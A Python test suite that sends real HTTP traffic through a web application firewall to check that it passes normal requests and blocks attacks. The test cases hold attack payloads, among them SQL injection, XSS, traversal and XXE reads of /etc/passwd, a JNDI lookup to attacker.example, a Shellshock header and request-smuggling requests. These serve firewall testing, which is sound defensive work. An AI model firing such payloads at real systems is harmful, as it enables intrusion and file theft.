"""
End-to-end tests: real HTTP traffic through the WAF to the demo backend.
"""
import concurrent.futures
import json
import os
import shutil
import subprocess
import tempfile
import time
import unittest
import urllib.parse

from harness import ROOT, Backend, Waf, next_source_ip

CORPUS = os.path.join(ROOT, "tests", "corpus")


def load_corpus(path):
    with open(path, encoding="utf-8") as f:
        return [l.rstrip("\n") for l in f if l.strip() and not l.startswith("#")]


class WafTestCase(unittest.TestCase):
    """Starts one backend + WAF per test class."""

    extra_env = None

    @classmethod
    def setUpClass(cls):
        cls.backend = Backend()
        cls.waf = Waf(cls.backend.port, extra_env=cls.extra_env)

    @classmethod
    def tearDownClass(cls):
        stderr = cls.waf.stop()
        cls.backend.stop()
        if "Sanitizer" in stderr:
            raise AssertionError("sanitizer report from the WAF:\n" + stderr)


class LegitimateTraffic(WafTestCase):
    def test_normal_requests_pass(self):
        w = self.waf
        self.assertEqual(w.get("/").status, 200)
        r = w.get(w.query("/search", q="hiking boots"))
        self.assertEqual(r.status, 200)
        self.assertEqual(r.json()["query"], "hiking boots")
        self.assertEqual(w.get("/products/3").status, 200)
        self.assertEqual(w.get("/products/999").status, 404)  # backend errors pass through
        self.assertEqual(w.request("HEAD", "/").status, 200)
        self.assertEqual(w.request("OPTIONS", "/").status, 204)
        self.assertEqual(w.request("DELETE", "/api/comments/1").status, 200)

    def test_forms_json_and_uploads(self):
        w = self.waf
        r = w.request("POST", "/login", body="username=demo&password=demo123",
                      headers={"Content-Type": "application/x-www-form-urlencoded"})
        self.assertEqual(r.status, 200)
        r = w.request("POST", "/api/comments", body={"author": "Ann O'Neil", "text": "Great boots, 10/10 & would buy again <3"})
        self.assertEqual(r.status, 201)
        boundary = "----miniwaf"
        body = (f"--{boundary}\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nHoliday photos\r\n"
                f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"notes.txt\"\r\n"
                f"Content-Type: text/plain\r\n\r\nrun: python3 app.py; SELECT a FROM b\r\n--{boundary}--\r\n")
        r = w.request("POST", "/upload", body=body, headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
        self.assertEqual(r.status, 200, r.text())
        self.assertEqual(r.json()["received"][0]["filename"], "notes.txt")

    def test_benign_corpus_is_never_blocked(self):
        w = self.waf
        for value in load_corpus(os.path.join(CORPUS, "benign.txt")):
            with self.subTest(value=value):
                r = w.get(w.query("/search", q=value))
                self.assertEqual(r.status, 200, f"blocked benign query {value!r}")
                r = w.request("POST", "/api/comments", body={"author": "tester", "text": value})
                self.assertEqual(r.status, 201, f"blocked benign comment {value!r}")

    def test_large_response_is_streamed_intact(self):
        r = self.waf.get("/big?kb=2048")
        self.assertEqual(r.status, 200)
        self.assertEqual(len(r.body), 2048 * 1024)
        self.assertEqual(r.body[:16], b"0123456789abcdef")


class HeaderRewriting(WafTestCase):
    def test_forwarded_headers_and_hop_by_hop(self):
        src = next_source_ip()
        r = self.waf.request("POST", "/echo", body="a=1", source=src,
                             headers={"X-Forwarded-For": "6.6.6.6", "X-Real-IP": "6.6.6.6",
                                      "Connection": "keep-alive, X-Secret", "X-Secret": "hop",
                                      "Content-Type": "application/x-www-form-urlencoded"})
        self.assertEqual(r.status, 200)
        seen = r.json()["headers"]
        self.assertEqual(seen["X-Forwarded-For"], src, "client-supplied X-Forwarded-For must be replaced")
        self.assertEqual(seen["X-Real-IP"], src)
        self.assertEqual(seen["X-Forwarded-Proto"], "http")
        self.assertEqual(seen["Connection"], "close")
        self.assertNotIn("X-Secret", seen, "headers nominated by Connection are hop-by-hop")
        self.assertEqual(seen["X-Request-ID"], r.header("X-Request-ID"))
        self.assertEqual(seen["Accept-Encoding"], "identity")

    def test_chunked_request_is_dechunked(self):
        raw = (b"POST /echo HTTP/1.1\r\nHost: shop\r\nUser-Agent: test\r\nTransfer-Encoding: chunked\r\n"
               b"Content-Type: text/plain\r\n\r\n5\r\nhello\r\n6\r\n world\r\n0\r\n\r\n")
        resp = self.waf.raw(raw)
        head, _, body = resp.partition(b"\r\n\r\n")
        self.assertIn(b"200 OK", head.split(b"\r\n")[0])
        data = json.loads(body)
        self.assertEqual(data["body"], "hello world")
        self.assertEqual(data["headers"]["Content-Length"], "11")
        self.assertNotIn("Transfer-Encoding", data["headers"])

    def test_response_hardening(self):
        r = self.waf.get("/health")
        self.assertIsNone(r.header("Server"))
        self.assertIsNone(r.header("X-Powered-By"))
        self.assertEqual(r.header("X-Content-Type-Options"), "nosniff")
        self.assertEqual(r.header("X-Frame-Options"), "SAMEORIGIN")
        self.assertEqual(r.header("Connection"), "close")
        self.assertRegex(r.header("X-Request-ID"), r"^[0-9a-f]{16}$")


class AttackDetection(WafTestCase):
    EXPECTED = {
        "sqli.txt": {"sqli"},
        "xss.txt": {"xss"},
        "traversal.txt": {"traversal", "lfi"},
        "cmdi.txt": {"cmdi"},
        "ssrf.txt": {"ssrf"},
    }

    def test_attack_corpus_is_blocked_with_correct_category(self):
        w = self.waf
        total = 0
        for fname, cats in self.EXPECTED.items():
            for payload in load_corpus(os.path.join(CORPUS, "attacks", fname)):
                with self.subTest(file=fname, payload=payload):
                    # existing %XX escapes are sent verbatim (double/overlong encodings stay intact)
                    r = w.get("/search?q=" + urllib.parse.quote(payload, safe="%"))
                    self.assertEqual(r.status, 403, f"not blocked: {payload!r}")
                    ev = w.event_for(r)
                    self.assertIsNotNone(ev, "no security event recorded")
                    self.assertEqual(ev["action"], "BLOCK")
                    self.assertTrue(cats & set(ev["categories"]),
                                    f"{payload!r} categorised as {ev['categories']}, expected one of {cats}")
                    self.assertTrue(ev["matches"][0]["reason"])
                    total += 1
        self.assertGreater(total, 90)

    def test_attacks_in_body_cookie_and_header(self):
        w = self.waf
        r = w.request("POST", "/login", body="username=admin'--&password=x",
                      headers={"Content-Type": "application/x-www-form-urlencoded"})
        self.assertEqual(r.status, 403)
        r = w.request("POST", "/api/comments", body={"text": {"nested": ["<svg onload=alert(1)>"]}})
        self.assertEqual(r.status, 403)
        r = w.get("/", headers={"Cookie": "prefs=..%2f..%2f..%2fetc%2fpasswd"})
        self.assertEqual(r.status, 403)
        r = w.get("/", headers={"X-Api-Version": "${jndi:ldap://attacker.example/x}"})
        self.assertEqual(r.status, 403)
        r = w.get("/", headers={"User-Agent": "() { :;}; /bin/bash -c 'id'"})
        self.assertEqual(r.status, 403)
        r = w.request("POST", "/xml", body='<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
                      headers={"Content-Type": "application/xml"})
        self.assertEqual(r.status, 403)
        ev = w.event_for(r)
        self.assertIn("xxe", ev["categories"])

    def test_upload_with_dangerous_extension(self):
        b = "XyZ"
        body = (f"--{b}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"shell.php\"\r\n\r\n"
                f"<?php echo 1; ?>\r\n--{b}--\r\n")
        r = self.waf.request("POST", "/upload", body=body, headers={"Content-Type": f"multipart/form-data; boundary={b}"})
        self.assertEqual(r.status, 403)

    def test_scanner_user_agent_is_flagged(self):
        r = self.waf.get("/", headers={"User-Agent": "sqlmap/1.7.2#stable (https://sqlmap.org)"})
        self.assertEqual(r.status, 200)  # high severity alone stays below the default threshold
        ev = self.waf.event_for(r)
        self.assertEqual(ev["action"], "DETECT")
        self.assertIn("scanner", ev["categories"])

    def test_block_page_does_not_leak_rule_details(self):
        r = self.waf.get(self.waf.query("/search", q="<script>alert(1)</script>"), headers={"Accept": "application/json"})
        self.assertEqual(r.status, 403)
        body = r.json()
        self.assertEqual(set(body), {"error", "status", "request_id"})
        self.assertNotIn("xss", r.text().lower())

    def test_response_information_leak_is_detected(self):
        r = self.waf.get("/debug/error")
        self.assertEqual(r.status, 500)
        evs = self.waf.events(source="response", q=r.header("X-Request-ID"))
        self.assertTrue(evs)
        self.assertIn("infoleak", evs[0]["categories"])


class ProtocolEnforcement(WafTestCase):
    def status_of(self, raw):
        resp = self.waf.raw(raw)
        line = resp.split(b"\r\n", 1)[0]
        return int(line.split()[1]) if line.startswith(b"HTTP/1.1 ") else None

    def test_method_and_version(self):
        self.assertEqual(self.waf.request("TRACE", "/").status, 405)
        self.assertEqual(self.status_of(b"GET / HTTP/2.0\r\nHost: a\r\n\r\n"), 505)
        self.assertEqual(self.status_of(b"GET  / HTTP/1.1\r\nHost: a\r\n\r\n"), 400)

    def test_request_smuggling_indicators(self):
        cl_te = b"POST /echo HTTP/1.1\r\nHost: a\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n"
        self.assertEqual(self.status_of(cl_te), 403)
        self.assertEqual(self.status_of(b"POST / HTTP/1.1\r\nHost: a\r\nTransfer-Encoding: xchunked\r\n\r\n"), 400)
        self.assertEqual(self.status_of(b"POST / HTTP/1.1\r\nHost: a\r\nTransfer-Encoding : chunked\r\n\r\n0\r\n\r\n"), 403)
        self.assertEqual(self.status_of(b"POST / HTTP/1.1\r\nHost: a\r\nContent-Length: 1\r\nContent-Length: 2\r\n\r\nab"), 400)
        self.assertEqual(self.status_of(b"POST / HTTP/1.1\r\nHost: a\r\nTransfer-Encoding: chunked\r\n\r\nzz\r\n"), 400)
        evs = self.waf.events(category="smuggling")
        self.assertGreaterEqual(len(evs), 3)

    def test_size_limits(self):
        self.assertEqual(self.waf.get("/" + "a" * 5000).status, 414)
        big_header = b"GET / HTTP/1.1\r\nHost: a\r\nX-Big: " + b"b" * 20000 + b"\r\n\r\n"
        self.assertEqual(self.status_of(big_header), 431)
        self.assertEqual(self.status_of(b"POST / HTTP/1.1\r\nHost: a\r\nContent-Length: 99999999\r\n\r\n"), 413)

    def test_path_escape(self):
        resp = self.waf.raw(b"GET /static/../../../etc/passwd HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\n\r\n")
        self.assertIn(b" 403 ", resp.split(b"\r\n", 1)[0])


class AccessControl(WafTestCase):
    def test_denylist_and_allowlist(self):
        w = self.waf
        bad, good = next_source_ip(), next_source_ip()
        self.assertEqual(w.get("/", source=bad).status, 200)
        r = w.api("POST", "/api/ip", {"list": "deny", "cidr": bad, "note": "test"})
        self.assertEqual(r.status, 200, r.text())
        self.assertEqual(w.get("/", source=bad).status, 403)
        self.assertEqual(w.get("/", source=good).status, 200)
        w.api("DELETE", "/api/ip?" + urllib.parse.urlencode({"list": "deny", "cidr": bad}))
        self.assertEqual(w.get("/", source=bad).status, 200)

        # trusted clients bypass inspection entirely
        w.api("POST", "/api/ip", {"list": "allow", "cidr": good, "note": "pentest box"})
        self.assertEqual(w.get(w.query("/search", q="<script>alert(1)</script>"), source=good).status, 200)

    def test_blocked_client_does_not_flood_event_log(self):
        w = self.waf
        src = next_source_ip()
        w.api("POST", "/api/ip", {"list": "deny", "cidr": src, "note": "flood test"})
        before = w.api("GET", "/api/stats").json()["ip_blocked"]
        for _ in range(30):
            self.assertEqual(w.get("/", source=src).status, 403)
        self.assertEqual(w.api("GET", "/api/stats").json()["ip_blocked"] - before, 30)
        self.assertEqual(len(w.events(source="ipfilter", ip=src)), 1)

    def test_cidr_denylist(self):
        w = self.waf
        w.api("POST", "/api/ip", {"list": "deny", "cidr": "127.200.0.0/16", "note": "range"})
        self.assertEqual(w.get("/", source="127.200.3.4").status, 403)
        self.assertEqual(w.get("/", source="127.201.3.4").status, 200)

    def test_rate_limit_escalates_to_temporary_block(self):
        w = self.waf
        w.set_config(rate_limit_rps=2, rate_limit_burst=5, rate_limit_block_after=5, temp_block_seconds=60)
        try:
            src, other = next_source_ip(), next_source_ip()
            codes = [w.get("/health", source=src).status for _ in range(15)]
            self.assertEqual(codes[:5], [200] * 5)
            self.assertIn(429, codes)
            self.assertEqual(codes[-1], 403, f"expected temporary block, got {codes}")
            self.assertEqual(w.get("/health", source=other).status, 200)
            ips = w.api("GET", "/api/ip").json()
            self.assertIn(src, [e["cidr"] for e in ips["temp"]])
            # operator unblocks the client
            w.api("DELETE", "/api/ip?" + urllib.parse.urlencode({"list": "temp", "cidr": src}))
            self.assertEqual(w.get("/health", source=src).status, 200)
        finally:
            w.set_config(rate_limit_rps=1000, rate_limit_burst=2000)

    def test_correlation_blocks_multi_vector_attacker(self):
        w = self.waf
        w.set_config(correlation_enabled=True, correlation_min_categories=3)
        try:
            src = next_source_ip()
            for payload in ["' OR 1=1--", "<script>alert(1)</script>", "../../../etc/passwd"]:
                self.assertEqual(w.get(w.query("/search", q=payload), source=src).status, 403)
            self.assertEqual(w.get("/", source=src).status, 403, "attacker should now be temporarily blocked")
            evs = w.events(source="correlation", ip=src)
            self.assertTrue(evs)
            self.assertIn("multi-vector", evs[0]["note"])
        finally:
            w.set_config(correlation_enabled=False)


class Modes(WafTestCase):
    def test_detect_mode_logs_but_forwards(self):
        w = self.waf
        w.set_config(mode="detect")
        try:
            r = w.get(w.query("/search", q="1' UNION SELECT password FROM users--"))
            self.assertEqual(r.status, 200)
            ev = w.event_for(r)
            self.assertEqual(ev["action"], "DETECT")
            self.assertIn("would have been blocked", ev["note"])
        finally:
            w.set_config(mode="block")
        self.assertEqual(w.get(w.query("/search", q="1' UNION SELECT password FROM users--")).status, 403)

    def test_sensitivity_controls_blocking(self):
        w = self.waf
        attack = w.query("/", q="x", foo="bar")
        r = w.get("/", headers={"User-Agent": "nikto/2.5"})
        self.assertEqual(r.status, 200)  # one high finding (4) < threshold 5
        w.set_config(sensitivity=4)
        try:
            self.assertEqual(w.get("/", headers={"User-Agent": "nikto/2.5"}).status, 403)  # threshold 3
        finally:
            w.set_config(sensitivity=2)
        self.assertEqual(w.get(attack).status, 200)

    def test_custom_rule_toggle_and_exclusion(self):
        w = self.waf
        r = w.api("POST", "/api/rules", {"category": "custom", "severity": "critical", "action": "deny",
                                         "targets": "ARGS", "operator": "contains", "argument": "internal-only",
                                         "message": "Internal marker"})
        self.assertEqual(r.status, 201, r.text())
        rid = r.json()["id"]
        self.assertEqual(w.get(w.query("/search", q="internal-only")).status, 403)
        w.api("PATCH", f"/api/rules/{rid}", {"enabled": False})
        self.assertEqual(w.get(w.query("/search", q="internal-only")).status, 200)
        w.api("DELETE", f"/api/rules/{rid}")

        # false positive workflow: block -> mark FP -> allowed on that path/param only
        xss = "<b onclick=alert(1)>hi</b>"
        r = w.get(w.query("/cms/preview", html=xss))
        self.assertEqual(r.status, 403)
        ev = w.event_for(r)
        fp = w.api("POST", f"/api/events/{ev['id']}/false-positive", {"scope": "parameter"})
        self.assertEqual(fp.status, 201, fp.text())
        self.assertEqual(w.get(w.query("/cms/preview", html=xss)).status, 404)  # forwarded; backend 404
        self.assertEqual(w.get(w.query("/cms/preview", other=xss)).status, 403)
        self.assertEqual(w.get(w.query("/search", html=xss)).status, 403)


class LoggingAndPrivacy(WafTestCase):
    def test_event_log_is_json_and_redacted(self):
        w = self.waf
        r = w.get(w.query("/search", q="<script>alert(1)</script>", password="hunter2-secret", api_key="AKIAEXAMPLE"))
        self.assertEqual(r.status, 403)
        r = w.request("POST", "/login", body="username=admin'--&password=Sup3rS3cret!",
                      headers={"Content-Type": "application/x-www-form-urlencoded",
                               "Authorization": "Bearer eyJhbGciOiJIUzI1NiJ9.e30.secret", "Cookie": "session=abcdef123"})
        self.assertEqual(r.status, 403)
        time.sleep(0.2)
        with open(w.event_log, encoding="utf-8") as f:
            lines = f.read().splitlines()
        self.assertTrue(lines)
        for line in lines:
            json.loads(line)  # every line is valid JSON
        text = "\n".join(lines)
        for secret in ["hunter2-secret", "AKIAEXAMPLE", "Sup3rS3cret", "eyJhbGciOiJIUzI1NiJ9", "abcdef123"]:
            self.assertNotIn(secret, text)
        self.assertIn("[REDACTED]", text)


class Concurrency(WafTestCase):
    def test_parallel_mixed_traffic(self):
        w = self.waf
        cases = [("/search?q=boots", 200), ("/products/1", 200), ("/search?q=%3Cscript%3E", 403),
                 ("/files?name=..%2f..%2fetc%2fpasswd", 403), ("/big?kb=64", 200)]
        jobs = cases * 40

        def run(case):
            return w.get(case[0]).status == case[1]

        with concurrent.futures.ThreadPoolExecutor(max_workers=24) as ex:
            results = list(ex.map(run, jobs))
        self.assertEqual(sum(results), len(jobs))
        stats = w.api("GET", "/api/stats").json()
        self.assertGreaterEqual(stats["total"], len(jobs))


class UpstreamFailure(unittest.TestCase):
    def test_unreachable_upstream_returns_502(self):
        with __import__("socket").socket() as s:
            s.bind(("127.0.0.1", 0))
            dead_port = s.getsockname()[1]
        waf = Waf(dead_port)
        try:
            self.assertEqual(waf.get("/").status, 502)
            time.sleep(0.2)
            health = waf.api("GET", "/api/health", token=None).json()
            self.assertEqual(health["upstream"]["port"], dead_port)
        finally:
            self.assertNotIn("Sanitizer", waf.stop())


@unittest.skipUnless(shutil.which("openssl"), "openssl CLI not available")
class TlsTermination(unittest.TestCase):
    def test_https_listener(self):
        d = tempfile.mkdtemp()
        cert, key = os.path.join(d, "c.pem"), os.path.join(d, "k.pem")
        subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-subj", "/CN=localhost",
                        "-days", "1", "-keyout", key, "-out", cert], check=True, capture_output=True)
        backend = Backend()
        waf = Waf(backend.port, tls=(cert, key))
        try:
            r = waf.request("POST", "/echo", body="x=1", headers={"Content-Type": "application/x-www-form-urlencoded"})
            self.assertEqual(r.status, 200)
            self.assertEqual(r.json()["headers"]["X-Forwarded-Proto"], "https")
            self.assertIn("max-age", r.header("Strict-Transport-Security"))
            self.assertEqual(waf.get(waf.query("/search", q="' or 1=1--")).status, 403)
        finally:
            self.assertNotIn("Sanitizer", waf.stop())
            backend.stop()
            shutil.rmtree(d, ignore_errors=True)


if __name__ == "__main__":
    unittest.main()
